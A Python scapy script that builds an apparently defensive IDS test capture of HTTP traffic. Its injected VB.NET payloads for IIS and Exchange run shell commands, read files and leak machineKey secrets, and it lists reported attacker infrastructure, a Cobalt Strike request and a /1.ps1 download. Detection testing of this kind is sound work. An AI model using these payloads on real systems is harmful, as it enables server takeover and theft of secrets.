import sys
from scapy.all import Ether, IP, TCP, wrpcap


def packet_stream(client, server, sport, request, response):
    packets = []
    seq = 100
    ack = 500
    packets.append(Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') /
                   IP(src=client, dst=server) /
                   TCP(sport=sport, dport=80, flags='S', seq=seq, ack=0))
    packets.append(Ether(src='02:00:00:00:00:02', dst='02:00:00:00:00:01') /
                   IP(src=server, dst=client) /
                   TCP(sport=80, dport=sport, flags='SA', seq=ack, ack=seq + 1))
    packets.append(Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') /
                   IP(src=client, dst=server) /
                   TCP(sport=sport, dport=80, flags='A', seq=seq + 1, ack=ack + 1))
    packets.append(Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') /
                   IP(src=client, dst=server) /
                   TCP(sport=sport, dport=80, flags='PA', seq=seq + 1, ack=ack + 1) /
                   request)
    packets.append(Ether(src='02:00:00:00:00:02', dst='02:00:00:00:00:01') /
                   IP(src=server, dst=client) /
                   TCP(sport=80, dport=sport, flags='PA', seq=ack + 1,
                       ack=seq + 1 + len(request)) /
                   response)
    packets.append(Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') /
                   IP(src=client, dst=server) /
                   TCP(sport=sport, dport=80, flags='FA',
                       seq=seq + 1 + len(request), ack=ack + 1 + len(response)))
    packets.append(Ether(src='02:00:00:00:00:02', dst='02:00:00:00:00:01') /
                   IP(src=server, dst=client) /
                   TCP(sport=80, dport=sport, flags='FA',
                       seq=ack + 1 + len(response), ack=seq + 2 + len(request)))
    packets.append(Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') /
                   IP(src=client, dst=server) /
                   TCP(sport=sport, dport=80, flags='A',
                       seq=seq + 2 + len(request), ack=ack + 2 + len(response)))
    for index, packet in enumerate(packets):
        packet.time = 1795000000 + len(all_packets) / 100 + index / 100
    all_packets.extend(packets)


all_packets = []
server = '198.51.100.10'

path = '/:",1)/default.aspx'
packet_stream('192.0.2.40', server, 40040,
              ('GET ' + path + ' HTTP/1.1\r\nHost: example.test\r\n\r\n').encode(),
              b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.41', server, 40041,
              (b'GET /normal HTTP/1.1\r\nHost: example.test\r\n'
               b'X-VulTriggered: 1\r\nX-Marker: hackedhacked\r\n\r\n'),
              b'HTTP/1.1 200 OK\r\n\r\n')

for index, folder in enumerate(('0123456789abcdef', 'fedcba9876543210',
                                'a1b2c3d4e5f67890', '0011223344556677'), 1):
    path = '/.../.../.../Windows/WinSxS/%s_aspnet_webadmin_b03f5f7f11d50a3a/default.aspx' % folder
    packet_stream('192.0.2.42', server, 40050 + index,
                  ('GET ' + path + ' HTTP/1.1\r\nHost: example.test\r\n\r\n').encode(),
                  b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.43', server, 40043,
              (b'POST /normal HTTP/1.1\r\nHost: example.test\r\nContent-Type: text/plain\r\n'
               b'Content-Length: 70\r\n\r\n'
               b'Shared Sub New ... HttpContext.Current.Response.Write("test")'),
              b'HTTP/1.1 200 OK\r\n\r\n')

packet_stream('192.0.2.44', server, 40044,
              b'GET /o_Ab12Cd.txt HTTP/1.1\r\nHost: example.test\r\n\r\n',
              b'HTTP/1.1 200 OK\r\n\r\n')

packet_stream('192.0.2.45', server, 40045,
              ('GET /' + ('A' * 260) + ' HTTP/1.1\r\nHost: example.test\r\n\r\n').encode(),
              b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.46', server, 40046,
              (b'GET /%2e%2e%2e%2f%u201d%u2028Shared%20Sub%20New HTTP/1.1\r\n'
               b'Host: example.test\r\n\r\n'),
              b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.47', server, 40047,
              (b'GET /%252e%252e%252e%252f%25u201c%25u2028%23End%20ExternalSource HTTP/1.1\r\n'
               b'Host: example.test\r\n\r\n'),
              b'HTTP/1.1 400 Bad Request\r\n\r\n')

packet_stream('192.0.2.48', server, 40048,
              b'GET /foo/(X(A))/..?x=1 HTTP/1.1\r\nHost: example.test\r\n\r\n',
              b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.49', server, 40049,
              (b'GET /normal?x=/%2e%2e%2e%2f%u201d%u2028Shared%20Sub%20New HTTP/1.1\r\n'
               b'Host: example.test\r\n\r\n'),
              b'HTTP/1.1 200 OK\r\n\r\n')

packet_stream('192.0.2.50', server, 40050,
              b'GET /%252525252e%252525252e/ HTTP/1.1\r\nHost: example.test\r\n\r\n',
              b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.51', server, 40051,
              b'GET /.../.../.../%u201d HTTP/1.1\r\nHost: example.test\r\n\r\n',
              b'HTTP/1.1 400 Bad Request\r\n\r\n')

path = '/.../.../.../\u201d\u2028Shared Sub New'
packet_stream('192.0.2.52', server, 40052,
              ('GET ' + path + ' HTTP/1.1\r\nHost: example.test\r\n\r\n').encode(),
              b'HTTP/1.1 404 Not Found\r\n\r\n')

packet_stream('192.0.2.53', server, 40053,
              b'GET /foo%2f%28X%28A%29%29%2f%2e%2e?x=1 HTTP/1.1\r\nHost: example.test\r\n\r\n',
              b'HTTP/1.1 404 Not Found\r\n\r\n')

requests = b''.join(
    (b'GET /normal HTTP/1.1\r\nHost: example.test\r\n' +
     (b'X-VulTriggered: 1\r\n' if index == 3 else b'') +
     b'\r\n')
    for index in range(4)
)
responses = b'HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n' * 4
packet_stream('192.0.2.54', server, 40054, requests, responses)

packet_stream('192.0.2.55', server, 40055,
              b'POST /check HTTP/1.1\r\nHost: example.test\r\nContent-Length: 21\r\n\r\nNEMESIIS-RCE:deadbeef',
              b'HTTP/1.1 404 Not Found\r\n\r\n')

# Shapes observed in a December 2026 incident. Addresses are documentation
# ranges and every WinSxS build identifier is invented, so no request names a
# folder that exists.
clock = [1795000000 + len(all_packets) / 100 + 1]


def exchange_stream(client, server, sport, exchanges, dport=80, delay=0.01, pipelined=False):
    packets = []
    state = {'client': 100, 'server': 500}

    def send(from_client, flags, data=b''):
        source, target = (client, server) if from_client else (server, client)
        ports = (sport, dport) if from_client else (dport, sport)
        mine, theirs = ('client', 'server') if from_client else ('server', 'client')
        packet = (Ether(src='02:00:00:00:00:01' if from_client else '02:00:00:00:00:02',
                        dst='02:00:00:00:00:02' if from_client else '02:00:00:00:00:01') /
                  IP(src=source, dst=target) /
                  TCP(sport=ports[0], dport=ports[1], flags=flags, seq=state[mine],
                      ack=0 if flags == 'S' else state[theirs]))
        if data:
            packet = packet / data
        clock[0] += 0.01
        packet.time = clock[0]
        packets.append(packet)
        state[mine] += len(data) + (1 if 'S' in flags or 'F' in flags else 0)

    def payload(from_client, data):
        for offset in range(0, len(data), 1400):
            send(from_client, 'PA', data[offset:offset + 1400])
        send(not from_client, 'A')

    send(True, 'S')
    send(False, 'SA')
    send(True, 'A')
    answered = True
    if pipelined:
        for request, _ in exchanges:
            payload(True, request)
    for request, response in exchanges:
        if not pipelined:
            payload(True, request)
        if response is None:
            answered = False
            break
        clock[0] += delay
        payload(False, response)
    if answered:
        send(True, 'FA')
        send(False, 'FA')
        send(True, 'A')
    all_packets.extend(packets)


def reply(status, body=b'', headers=()):
    reason = {200: 'OK', 302: 'Found', 401: 'Unauthorized', 404: 'Not Found', 500: 'Internal Server Error'}[status]
    lines = ['HTTP/1.1 %d %s' % (status, reason)] + list(headers) + ['Content-Length: %d' % len(body)]
    return '\r\n'.join(lines).encode() + b'\r\n\r\n' + body


QUOTE, OPEN_QUOTE, LINE = '\u201d', '\u201c', '\u2028'
WEBADMIN = '/Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_'
BUILD_ABSENT = '4.0.00001.0_none_00000000000000a1'
BUILD_PRESENT = '4.0.00002.0_none_00000000000000b2'
BACKSLASHES = '?\\\\..' + '\\..' * 13 + '?x'


def blind_uri(variable, marker, segments, build, padding):
    code = LINE.join((
        '#If P=0', 'End Sub', 'Shared Sub New',
        'Dim %s=HttpContext.Current.Response' % variable,
        'Dim n=CreateObject(%sWScript.Shell%s)' % (QUOTE, QUOTE),
        'n.Run(HttpContext.Current.Request(%sc%s),0,False)' % (QUOTE, QUOTE),
        '%s.End' % variable, 'End Sub', 'Sub R(__ctrl)', '#Const P=1', '#EndIf'))
    return ('/(X(A))/:' + QUOTE + ',1)' + LINE + code + LINE + "'" + marker + "'" +
            '/...' * segments + WEBADMIN + build + '/default.aspx/' + 's' * padding + '/..' +
            BACKSLASHES)


def stored_uri(statements, opening=QUOTE):
    code = LINE.join(statements).replace('<', opening).replace('>', QUOTE)
    return ('/:' + opening + ',1)' + LINE + code + LINE + '/...' * 6 + WEBADMIN +
            '4.0.00003.0_none_00000000000000c3/default.aspx/' + 's' * 40 + '/..?x')


def blind_post(uri, host, extra=''):
    return (('POST ' + uri + ' HTTP/1.1\r\nHost: ' + host + '\r\n' + extra +
             'Content-Type: text/plain\r\nContent-Length: 70\r\n\r\n').encode() +
            b'c=' + b'fixture-placeholder'.ljust(68, b'.'))


def get(uri, extra=''):
    return ('GET ' + uri + ' HTTP/1.1\r\nHost: example.test\r\n' + extra + '\r\n').encode()


reference = blind_uri('k', 'f5b77843', 6, BUILD_PRESENT, 39)
assert len(reference) == 439 and len(reference.encode()) == 473

captured = (
    ('192.0.2.60', 'y', 'e859d6ac', 7, BUILD_ABSENT, 40, 404, 1885, 0.65),
    ('192.0.2.61', 'k', 'f5b77843', 6, BUILD_PRESENT, 39, 200, 0, 3.35),
    ('192.0.2.60', 'i', '44a10a57', 6, BUILD_PRESENT, 42, 500, 3420, 0.41),
    ('192.0.2.60', 'u', 'e8928c02', 6, BUILD_PRESENT, 37, 200, 0, 1.82),
    ('192.0.2.61', 'j', 'a2624d60', 6, BUILD_PRESENT, 44, 500, 3420, 0.60),
)
for index, (source, variable, marker, segments, build, padding, status, size, delay) in enumerate(captured):
    uri = blind_uri(variable, marker, segments, build, padding)
    exchange_stream(source, '198.51.100.30', 41000 + index,
                    [(blind_post(uri, '198.51.100.30'), reply(status, b'x' * size))], delay=delay)
    exchange_stream('198.51.100.20', '198.51.100.31', 41010 + index,
                    [(blind_post(uri, '198.51.100.30', 'X-Forwarded-For: %s\r\n' % source),
                      reply(status, b'x' * size))], delay=delay)

web = '198.51.100.32'
exchange_stream('192.0.2.70', web, 41070,
                [(get(stored_uri(('r.Headers(<X-Marker>)=<hackedhacked>', 'r.End'))),
                  reply(200, b'', ('X-Marker: hackedhacked',)))])
exchange_stream('192.0.2.71', web, 41071,
                [(get(stored_uri((
                    'Dim psi=New System.Diagnostics.ProcessStartInfo()',
                    'psi.FileName=<> & </>.Substring(0,0) & <cmd.exe>',
                    'psi.Arguments=<> & ChrW(47) & <c whoami > & ChrW(47) & <all>',
                    'psi.UseShellExecute=False', 'psi.RedirectStandardOutput=True',
                    'Dim pr=System.Diagnostics.Process.Start(psi)',
                    'r.Headers(<X-Marker>)=<pwned>',
                    'r.Write(pr.StandardOutput.ReadToEnd())', 'r.End'))),
                  reply(200, b'USER INFORMATION\r\nexample\\fixture\r\n', ('X-Marker: pwned',)))])
exchange_stream('192.0.2.72', web, 41072,
                [(get(stored_uri((
                    'r.Headers(<X-VulTriggered>)=<True>',
                    'r.Write(Web.Security.MachineKey.Encode(New Byte(){222,173,190,239},1))',
                    'r.End'), OPEN_QUOTE)),
                  reply(200, b'0' * 96, ('X-VulTriggered: True',)))])
exchange_stream('192.0.2.73', web, 41073,
                [(get(stored_uri((
                    'r.Write(<NEMESIIS-R>)', 'r.Write(<CE:>)',
                    'r.Write(System.Environment.MachineName)', 'r.End'))),
                  reply(200, b'NEMESIIS-RCE:FIXTUREHOST'))])
exchange_stream('192.0.2.74', web, 41074,
                [(get(stored_uri((
                    'r.Write(CreateObject(<WScript.Shell>).Exec(<cmd > & Chr(47) & '
                    '<c whoami&echo RCE:&set > & Chr(47) & <a 76275764-1>).StdOut.ReadAll())',))),
                  reply(200, b'example\\fixture\r\nRCE:\r\n76275763\r\n'))])

exchange_stream('192.0.2.75', web, 41075,
                [(get(stored_uri((
                    'System.Diagnostics.Process.Start(<cmd.exe>, '
                    'HttpContext.Current.Request.Headers(<X-Cmd>))',)), 'X-Cmd: fixture-value\r\n'),
                  reply(200))])
exchange_stream('192.0.2.76', web, 41076,
                [(get(stored_uri((
                    'r.Write(System.IO.File.ReadAllText('
                    'HttpContext.Current.Request.Headers(<X-Path>)))',)), 'X-Path: fixture-value\r\n'),
                  reply(200, b'fixture file content'))])

path, query = reference.split('?', 1)
variants = (
    path.replace(' ', '+'),
    path.replace(' ', '%20'),
    path.replace(' ', '%20').replace(LINE, '%E2%80%A8').replace(QUOTE, '%E2%80%9D'),
)
for index, variant in enumerate(variants):
    exchange_stream('192.0.2.%d' % (77 + index), web, 41077 + index,
                    [(blind_post(variant + '?' + query, web), reply(500, b'x' * 3420))])

exchange_stream('192.0.2.80', web, 41080, [(blind_post(reference, web), None)])

# A payload long enough to exhaust a backtracking expression before it reaches the traversal.
lengthy = reference.replace(LINE + '#If P=0', LINE + "'" + 'a' * 2000 + "'" + LINE + '#If P=0', 1)
exchange_stream('192.0.2.81', web, 41081, [(blind_post(lengthy, web), reply(500, b'x' * 3420))])

exchange_stream('192.0.2.90', web, 41090,
                [(get('/(S(abcdefghijklmnopqrstuvwx))/default.aspx'),
                  reply(302, b'', ('Location: /default.aspx',)))])
exchange_stream('192.0.2.91', web, 41091,
                [(get('/search?q=' + QUOTE + 'quoted' + QUOTE), reply(200, b'ok'))])
form = ('comment=' + QUOTE + 'quoted' + QUOTE).encode()
exchange_stream('192.0.2.92', web, 41092,
                [(b'POST /comment HTTP/1.1\r\nHost: example.test\r\n'
                  b'Content-Type: application/x-www-form-urlencoded\r\n'
                  b'Content-Length: %d\r\n\r\n' % len(form) + form, reply(200, b'ok'))])
exchange_stream('192.0.2.93', web, 41093,
                [(get('/normal'), reply(200, b'ok', ('X-Marker: something-else',)))])
exchange_stream('192.0.2.94', web, 41094,
                [(get('/normal', 'X-Cmd: fixture-value\r\n'), reply(200, b'ok'))])

probe = get(stored_uri(('r.Headers(<X-Marker>)=<hackedhacked>', 'r.End')))
exchange_stream('192.0.2.95', web, 41095,
                [(probe, reply(500, b'x' * 3420)), (get('/normal'), reply(200, b'ok'))],
                pipelined=True)
exchange_stream('192.0.2.96', web, 41096,
                [(get('/normal'), reply(404, b'missing')), (probe, reply(200))],
                pipelined=True)

for index, source in enumerate(('91.224.92.155', '79.133.42.141', '134.209.214.41',
                                '137.184.195.44', '75.127.14.90', '91.224.92.155')):
    exchange_stream(source, '198.51.100.40', 41100 + index, [], dport=443)

# The public proof of concept: its User-Agent on the request, its header on the response.
poc = stored_uri(('r.Write(<NEMESIIS-R>)', 'r.Write(<CE:>)', 'r.Headers(<X-NemesIIS>)=<0a1b2c3d>', 'r.Flush', 'r.End'))
exchange_stream('192.0.2.97', web, 41097,
                [(get(poc, 'User-Agent: nemesiis-cve-2026-142748-poc\r\n'), reply(200, b'', ('X-NemesIIS: 0a1b2c3d',)))])

# Contact from local hosts with post-exploitation infrastructure reported by Huntress.
from scapy.all import UDP, DNS, DNSQR
from scapy.layers.tls.record import TLS
from scapy.layers.tls.handshake import TLSClientHello
from scapy.layers.tls.extensions import TLS_Ext_ServerName, ServerName

exchange_stream('198.51.100.44', '129.226.91.205', 41200, [], dport=8081)
query = (Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') / IP(src='198.51.100.45', dst='192.0.2.53') /
         UDP(sport=41201, dport=53) / DNS(id=4120, rd=1, qd=DNSQR(qname='td-pool-01.f1push-eino.workers.dev')))
clock[0] += 0.01
query.time = clock[0]
all_packets.append(query)
hello = bytes(TLS(msg=[TLSClientHello(ext=[TLS_Ext_ServerName(servernames=[ServerName(servername=b'c05.45-39-198-18.sslip.io')])])]))
# Scapy fills the ClientHello random on each run, so a rerun differs in those bytes. When adding
# conversations, append their records to the committed capture instead of replacing it.
exchange_stream('198.51.100.46', '203.0.113.50', 41202, [(hello, None)], dport=443)
exchange_stream('198.51.100.47', '149.104.111.71', 41203,
                [(b'GET /x HTTP/1.1\r\nHost: 149.104.111.71\r\n\r\n', reply(404, b'missing'))])

# CVE-2026-105519: a cookieless token, then a dot-dot segment right before the query. The first is the
# public proof of concept's request form; the last three must stay silent.
iis = '198.51.100.33'
for index, (uri, status) in enumerate((
        ('/(X(A))/classified.aspx.js/ssssss/..?\\..\\\\\\?rid=a1b2c3', 200),
        ('/(x(a))/app/..?q=1', 404),
        ('/%28X%28A%29%29/owa/..%3Fx', 500),
        ('/(A(c2Vzc2lvbg))/app/x/%2e%2e?y=1', 302),
        ('/(S(abcdefghijklmnopqrstuvwx))/default.aspx?x=1', 200),
        ('/app/../default.aspx?x=1', 200),
        ('/app/..?next=/(X(A))/', 302))):
    exchange_stream('192.0.2.%d' % (100 + index), iis, 41300 + index, [(get(uri), reply(status, b'source'))])

# Contact from local hosts with post-exploitation infrastructure reported by Acronis TRU. The last
# request has the Cobalt Strike URI without its User-Agent and must not fire SID 1004873.
cobalt_agent = 'Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6'
exchange_stream('198.51.100.48', '144.31.6.10', 41400, [], dport=7444)
query = (Ether(src='02:00:00:00:00:01', dst='02:00:00:00:00:02') / IP(src='198.51.100.49', dst='192.0.2.53') /
         UDP(sport=41401, dport=53) / DNS(id=4140, rd=1, qd=DNSQR(qname='179.43.175.22.nip.io')))
clock[0] += 0.01
query.time = clock[0]
all_packets.append(query)
hello = bytes(TLS(msg=[TLSClientHello(ext=[TLS_Ext_ServerName(servernames=[ServerName(servername=b'friend-longest-interested-clients.trycloudflare.com')])])]))
exchange_stream('198.51.100.50', '203.0.113.51', 41402, [(hello, None)], dport=443)
exchange_stream('198.51.100.51', '203.0.113.52', 41403,
                [(('GET /Swagger/Display/ver2/ HTTP/1.1\r\nHost: 203.0.113.52\r\nUser-Agent: %s\r\n\r\n' % cobalt_agent).encode(), reply(200, b'ok'))])
exchange_stream('198.51.100.52', '203.0.113.52', 41404,
                [(b'GET /Swagger/Display/ver2/ HTTP/1.1\r\nHost: 203.0.113.52\r\nUser-Agent: Mozilla/5.0\r\n\r\n', reply(200, b'ok'))])
exchange_stream('198.51.100.53', '45.86.68.64', 41405,
                [(b'GET /1.ps1 HTTP/1.1\r\nHost: 45.86.68.64\r\n\r\n', reply(404, b'missing'))])

# The injection placed under an Exchange application folder (field report, 2026-12-13): a probe, a
# traversal to another application's page, the payload raw and percent-encoded, then ordinary requests
# that must stay silent. IIS logs a space as +; on the wire it is %20. Dots followed by spaces reach the
# page because Windows trims trailing dots and spaces.
from urllib.parse import quote
ews_payload = ('/EWS/X",1)' + LINE + LINE.join((
    '#End+ExternalSource', '#If+Nq', '#Else',
    'Dim+s=CType(System.Web.Configuration.WebConfigurationManager.GetSection("system.web/machineKey"),'
    'System.Web.Configuration.MachineKeySection):Response.Headers("X-K")=s.ValidationKey',
    'Response.Headers("ETag")="0000000000000000"', 'Response.End()', 'End+Sub', '#Const+Nq+=+True',
    'Interface+Z1', '#End+If')) + LINE +
    '#ExternalSource("BBBBBBBB/...+/...+/...+/...+/...+/Owa/popout.aspx/wssecurity/x509cert')
mail = '198.51.100.34'
for index, (uri, status) in enumerate((
        ('/EWS/' + 'A' * 200 + '/...%20/...%20/...%20/nq-no-such-page.aspx/wssecurity/x509cert', 404),
        ('/EWS/' + 'A' * 200 + '/...+/...+/...+/...+/...+/Owa/popout.aspx/wssecurity/x509cert', 500),
        (ews_payload.replace('+', '%20'), 200),
        (quote(ews_payload.replace('+', ' '), safe='/'), 200),
        ('/EWS/Exchange.asmx', 401),
        ('/owa/auth/logon.aspx', 200),
        ('/api/items(1,1)/detail', 200),
        ('/docs/and.../more.../readme.txt', 200))):
    request = ('POST ' + uri + ' HTTP/1.1\r\nHost: mail.example.test\r\nContent-Length: 0\r\n\r\n').encode()
    exchange_stream('192.0.2.%d' % (110 + index), mail, 41500 + index, [(request, reply(status, b''))])

wrpcap(sys.argv[1], all_packets)
